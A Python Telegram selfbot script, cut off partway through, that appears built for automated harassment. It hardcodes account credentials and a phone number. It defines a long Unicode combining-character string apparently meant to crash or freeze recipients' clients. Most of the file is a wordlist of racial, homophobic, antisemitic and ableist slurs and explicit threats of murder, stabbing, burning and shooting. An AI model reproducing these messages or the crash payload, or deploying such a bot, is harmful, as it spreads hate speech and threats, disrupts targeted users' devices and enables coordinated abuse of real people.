import asyncio
import html
import random
import re
import time
from datetime import datetime, timezone
from telethon import TelegramClient, events
from telethon.tl.functions.channels import EditBannedRequest
from telethon.tl.functions.messages import SendReactionRequest
from telethon.tl.types import (
    ChannelParticipantAdmin,
    ChannelParticipantCreator,
    ChatBannedRights,
    ReactionEmoji,
    SendMessageTypingAction,
    SendMessageRecordVideoAction,
    SendMessageRecordAudioAction,
    SendMessageUploadAudioAction,
    SendMessageUploadVideoAction,
    SendMessageUploadPhotoAction,
    SendMessageChooseStickerAction,
    SendMessageGamePlayAction,
    SendMessageChooseContactAction,
    SendMessageGeoLocationAction,
    SendMessageUploadDocumentAction,
    SendMessageCancelAction,
)
from telethon.tl.functions.messages import SetTypingRequest
from telethon.errors import FloodWaitError

API_ID = 37050475
API_HASH = "238234d983200326872f969d431d652d"
PHONE = "+639344608919"
SESSION_NAME = "selfbot_session"

START_TIME = datetime.now(timezone.utc)

CRASH_TEXT = """꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰꙰꙰꙰꙰⃟꙰⃟꙰⃟꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰꙰⃟⃟꙰꙰꙰꙰꙰꙰⃟꙰⃟꙰⃟꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰꙰⃟⃟꙰꙰꙰꙰꙰꙰⃟꙰⃟꙰⃟꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰꙰⃟⃟"꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰꙰꙰꙰꙰⃟꙰⃟꙰⃟꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰꙰⃟⃟꙰꙰꙰꙰꙰꙰⃟꙰⃟꙰⃟꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰꙰⃟⃟"꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰꙰꙰꙰꙰⃟꙰⃟꙰⃟꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰꙰⃟⃟꙰꙰꙰꙰꙰꙰⃟꙰⃟꙰⃟꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰꙰⃟⃟"""

DEFAULT_EMOJI = "🤮🫵"
DEFAULT_LABEL = "faggot"

WORDLIST = [
    "ur my bitch", "nigga ur a femboy and a loser", "ur heartbeat become faster",
    "ur lungs will get punched on", "niggas will kill you in cold blood",
    "your bones decayed and rotten", "no words this is my slaves", "i am the prodigy",
    "my bitch got knocked the fuck out by me", "i will fuck u and taze u bitch ass fat ass gay",
    "ur lungs will get punched on and i will severally keep hoeing u to death faggot",
    "bitch ass fucking whore", "u cant fight against me im unstoppable fat ass gay",
    "obese faggot i put pressure on you daily ur my fucking son", "ur ugly as fuck ur my bitch",
    "suck ur moms pussy bitch fat ass gay", "ur weak",
    "come pick ur dead body off the tombstone garbage infested whore",
    "u r wasted genes from diwata get out u cringe fat ass gay",
    "i will taze u to death and bash ur head in with a anvil",
    "ur own dream to manual faster than everyone and reach tiers gotten crushed by me bitching you badly",
    "slutty fucking retard", "subhuman fucking faggot", "y ur face looks like oily dealdough? fat ass gay",
    "isolated fucking loser", "u r uneducated as fuck u cringe dork fat ass gay",
    "carve my name on ur fucking hands cutslut", "niggas will beat u to death and wont look back at u",
    "i will make u bleed starve and cry to death n scream in agony faggot",
    "my mercy hides when u r my opponent fat ass gay", "jewish communitys dont claim this nigga",
    "i have no mercy fat ass gay", "shut the fuck up nigga you have no right to speak up against your god",
    "niggas will dislocate ur jaw easily u wont survive after i burn u alive", "pussy i will destroy ur cranium",
    "i will fuck u and taze u bitch ass fat ass gay", "ur a fucking femboy faggot",
    "eat my shitty on also suck ma fucking shoe fat ass gay", "garbage ass trash can ass loser ur ass as fuck",
    "shut the fuck up i broke ur fucking neck", "ur slow as fuck", "ur my bitch ngl ur the worst nigga i manualed",
    "everyone calls me unhuman cuz my strength so unstoppable y u fight against me u ugly ass? fat ass gay",
    "my accuracy > urs", "fuck ur big black pussy fat ass gay",
    "my typing speed is better than u combined with my accuracy ur so fucking shit and trash",
    "garbage ass nigga ur slow as fuck", "this is the pain u want right? reptile fat ass gay",
    "i will keep terrorizing you fuck nigga", "my bitch ran away from me its so bad he ran to trying to fight me back",
    "beg for forgiveness", "u can't defeat mo u poorman even tho u call ur idols fat ass gay",
    "you gotten stabbed multiple times",
    "ur mental health is fucked up you need health aid after i get done brutally hoeing you",
    "drunk ass fucking lost testosterone faggot shut the fuck up obese faggot",
    "nigga u cant think for shit ur fucking trash deadass", "unstabilized fucking alzheimers pedophile fucking died",
    "i will fuck u and taze u bitch ass fat ass gay", "ur in pain from me",
    "niggas will beat u to death and wont look back at u", "my bitch got knocked the fuck out by me",
    "nigga ur my bitch you cant acknowledge on how trash u are nigga you have no chance of winning because i always win and i am always right",
    "nobody else will fight u seriously cuz ur a trying hard bitch fat ass gay",
    "ur corpse gotten blew up shut the fuck up", "beg for mercy", "ur fucking shit",
    "fuck ur moms ugly black ass fat ass gay", "fight me back ur my fucking bitch ur slow as fuck",
    "ur in pain from me", "my bitch lost its thinking mid manual lmfao", "ur corpse gotten blew up shut the fuck up",
    "i dont acknowledge nig nogs like u", "ill pepper spray you pesticide", "ur my bitch you leech off me",
    "weak ass u fucking gay fat ass gay", "im the one who gives u fucking fear",
    "niggas will make u eat mold off the ground shut the fuck up", "u r beggar bitch ass fat ass gay",
    "paralyzed fucking loser u died to me shut the fuck up",
    "nigga got hoed by law and expects me to give him attention by hoeing him to death in a manual just for his deathbed to come",
    "shut the fuck up retard", "u cringe nigga js admit ur defeat fat ass gay",
    "nigga this is final destination for you its ur turn to die", "loser ass fuck nigga",
    "ur vision gotten blurry from me bitching u",
    "ur my bitch for eternal deadass ur a dyslexic loser ur malnourished and have no estrogen ur fucking slow",
    "hitler disowns u faggot", "keep clownung me u ugly ass but remember my name always fat ass gay",
    "ur slow as fuck and ur my bitch i will make u suffocate to death retarded ass nigga", "loser ass fuck nigga",
    "weak ass fucking soyboy pregnant transcender died to me",
    "nigga mind is twisted and is a fucking loser you are trash as fuck and is my fucking bitch and is slow and weak as fuck bow down to me you have no right to exist",
    "go fuck and kill ur skeleton body u r struggling against me dork fat ass gay",
    "everyone fears me they get in fear when im in chat", "my bitch needs a medical aid treatment",
    "ill make u suffocate in cold blood", "ur best wasn't enough for me u nigga as fuck fat ass gay",
    "niggas brutally stabbed you behind ur back and betrayed u and you got so hoed by me u decided to keep going to reach ur deathbed",
    "i will stab you with my kitchen knife and leave u dead on the body with no lifespan",
    "garbage ass fucking clone of me", "ur my bitch you leech off me", "addicted drug addict",
    "ur vision gotten blurry from me bitching u", "garbage ass fuck nigga", "ur my fucking son ur retarded",
    "drunk ass fucking lost testosterone faggot shut the fuck up obese faggot",
    "malnourished ass faggot u got hoed", "my bitch is enraged his veins are popping out as i am hoeing him",
    "insecure incesting faggot", "ur a fucking rodent", "i will brutally murder you",
    "weak ass fucking paralyzed loser died to me", "weak ass fucking soyboy pregnant transcender died to me",
    "u fucking suck ur my fucking bitch",
    "i pity you dog shit fucking faggot ur slow as fuck ur ugly as fuck bow the fuck down right infront of me you are just my slave",
    "ur corpse gotten blew up shut the fuck up", "ur my doggy",
    "i will hang u on a nazi flag sign nigga ur fucking retarded", "dementia patient ur a fucking retard",
    "ur on a wordlist ur fucking trash ur my fucking bitch", "ur infuriated shut the fuck up", "isolated doggy",
    "ur fucking slow", "stop getting ur lungs money stolen by me", "ur my fucking bitch and i hoed u",
    "loser ass fuck nigga", "you got fucking hoed just shut the fuck up", "my bitch needs a medical aid treatment",
    "ur permanently my fucking bitch", "i will stab you with my kitchen knife and leave u dead on the body with no lifespan",
    "shut the fuck up", "ur ugly as fuck and ur my bitch", "i put trauma on u ur fucking scared of me",
    "my bitch starting leaking to death while starving and i stomped on his body",
    "ur so fucking ass ur my fucking son ur weak as fuck", "addicted drug addict", "hitler disowns u faggot",
    "you have no estrogen ur my fucking son", "stop trying to fight back ur so fucking ass ur my bitch",
    "ur overdosing slowly on cocaine", "ur my bitch", "ur skin cells will be burned to death with oil faggot",
    "dementia patient ur a fucking retard", "you got fucking cucked by everyone and ur my fucking bitch",
    "nigga shut the fuck up ill slice ur tongue off faggot", "my personal hitman will come to kill you faggot ass dork",
    "ur my bitch", "im the fucking distributor the fastest ur slow as fuck",
    "nigga will get reincarnated as my fucking bitch",
    "ur mental health is fucked up you need health aid after i get done brutally hoeing you",
    "my typing speed is better than u combined with my accuracy ur so fucking shit and trash",
    "jewish communitys dont claim this nigga", "nigga i will drink ur plasma blood",
    "malnourished ass faggot u got hoed", "my bitch needs a medical aid treatment", "ur angry as fuck",
    "i will put pressure on ur neck and will choke u to death till u lose oxygen shut the fuck up slut",
    "shut the fuck up ur mentally ill ur retarded as fuck", "ur to shit to be a fucking deity ur trash as fuck",
    "my manual skills are so fast you think i auto beef when in reality i am number one and my fucking speed is the flash of fucking light and is faster than the people u admire even ur own prodigy speed sucks ass ur my fucking bitch",
    "i am a vampire i will fucking make u bleed to death and take ur soul and make u soulless faggot",
    "ur ugly as fuck", "i will stab you with my kitchen knife and leave u dead on the body with no lifespan",
    "ur my fucking bitch my baby brother will beat u up", "my bitch has a mental breakdown from me hoeing him",
    "my bitch got hoed so badly that he needs an memory refreshing its so bad", "ur my bitch",
    "ur my fucking bitch and i hoed u", "nig nog ass fucking loser u died to me", "my bitch has memory loss",
    "low tier ass fucking prodigy", "ur my fucking doggy ur a slut", "niggas will kill you in cold blood faggot",
    "my bitch got knocked the fuck out by me", "garbage ass queer fucking faggot ur ugly as fuck",
    "i will skin you alive and give u trauma whore", "pedophile u died to me ur my fucking bitch",
    "my bitch ran away from me its so bad he ran to trying to fight me back", "no name fucking nig nog",
    "dementia patient ur a fucking retard", "my bitch is enraged he is dying to me",
    "my antenna wires will choke you to death faggot", "i will skin you alive and give u trauma whore",
    "nigga this is final destination for you its ur turn to die", "my bitch got slaughter to death",
    "niggas brutally stabbed you behind ur back and betrayed u and you got so hoed by me u decided to keep going to reach ur deathbed",
    "i strike and make people fear when they see me sight", "im the one who gives u fucking fear",
    "i am the distributor the fucking one who shatters you to pieces",
    "shut the fuck up before i commit several arsons on you pussy ass whore",
    "im the fucking distributor the fastest ur slow as fuck", "beg for mercy", "i strangled this faggot to death",
    "isolated doggy", "ur my fucking bitch", "weak ass fucking king reptile", "ur infuriated shut the fuck up",
    "i make ur existence feel questioned", "niggas will rip ur fucking hair off and make u beg for mercy",
    "ur ugly as fuck ur my bitch", "garbage ass fucking clone of me", "my bitch is fucking shaking to death hes my fucking bitch",
    "im maximum threat to you", "you gotten stabbed multiple times",
    "my bitch is light work ur so fucking easy to manual and beat on ur my fucking bitch ur ugly as fuck my son ur ugly as fuck",
    "i am the soul taker that fucking fights back ur my fucking bitch", "shut the fuck up",
    "blow ur fucking head off with a m1 grenade fucking retard dead pedophile", "ur fucking suck ur my fucking bitch",
    "garbage ass queer fucking faggot ur ugly as fuck", "ur so fucking ass ur my son ur weak as fuck",
    "doggy ass whore died to me", "i have personal agent to personally kill you",
    "ur my fucking bitch my baby brother will beat up ur", "shut the fuck up ill murder you in the slums",
    "come pick ur dead body off the tombstone garbage infested whore",
    "we are not the same ur my bitch thats the difference between us so stop trying to secretly compare me to u when u cant comprehend shit",
    "malnourished ass faggot u got hoed", "ur my bitch you got hoed",
    "niggas will rip ur fucking hair off and make u beg for mercy", "loser ass fuck nigga",
    "nigga got hoed by law and expects me to give him attention by hoeing him to death in a manual just for his deathbed to come",
    "ur lungs will get punched on and i will severally keep hoeing u to death faggot", "im crying ur my son",
    "i have personal agent to personally kill you", "pussy i will dislocate ur limbs apart faggot",
    "suicidal fucking retard", "i will taze u to death and bash ur head in with a anvil",
    "ur vision gotten blurry from me bitching u", "garbage ass nigga cant establish shit nor accomplish shit",
    "you gotten stabbed multiple times", "im virtually abusing u i put trauma in ur life faggot",
    "shut the fuck up", "nigga ur a femboy and a loser ur fucking ass ur trash as fuck ur a loser ur a little fucking pedophile ur fucking ass",
    "u lost ur mind thinking is this why ur trash at fucking manual", "i make ur existence feel questioned",
    "fight me back ur my fucking bitch ur slow as fuck", "ur weak",
    "i will stab you with my kitchen knife and leave u dead on the body with no lifespan",
    "pedophile u died to me ur my fucking bitch", "i will shoot you in a drive by and leave u in critial condition",
    "shut the fuck up", "ur my bitch",
    "ur slow as fuck and ur my bitch i will make u suffocate to death retarded ass nigga",
    "pain is what i will give u whore", "my typing speed is better than u combined with my accuracy ur so fucking shit and trash",
    "ur overdosing slowly on cocaine", "i will keep terrorizing you fuck nigga", "pray for me to stop",
    "you overdose daily nigga shut the fuck up ur a drug addict ur slow as fuck",
    "paralyzed fucking loser u died to me shut the fuck up nigga i will drink ur plasma blood",
    "i control ur thoughts ur fucking retarded u incel", "i put fear into ur heart", "hitler disowns u faggot",
    "my accuracy > urs", "ur my bitch you leech off me",
    "i am a vampire i will fucking make u bleed to death and take ur soul and make u souless faggot",
    "i own ur entire fucking bloodline ur my bitch", "i put trauma on u ur fucking scared of me",
    "enraged fucking pedophile died to me", "niggas will dislocate ur jaw easily u wont survive after i burn u alive",
    "shut the fuck up", "pussi i will dislocate ur limbs apart faggot", "ur my fucking bitch u prey to me faggot",
    "you have no estrogen ur my fucking son",
    "its fear or flight choose one u chosen fear obviously because ur fucking scared to fight back",
    "shut the fuck up nigga you have no right to speup against your god",
    "i will burn u alive and taze ur dead worthless body after nigga?",
    "auto beefing fucking loser yes u auto beef and u wont prove it to me faggot",
    "nigga is spectating his death with his ass auto beefer hes my fucking bitch",
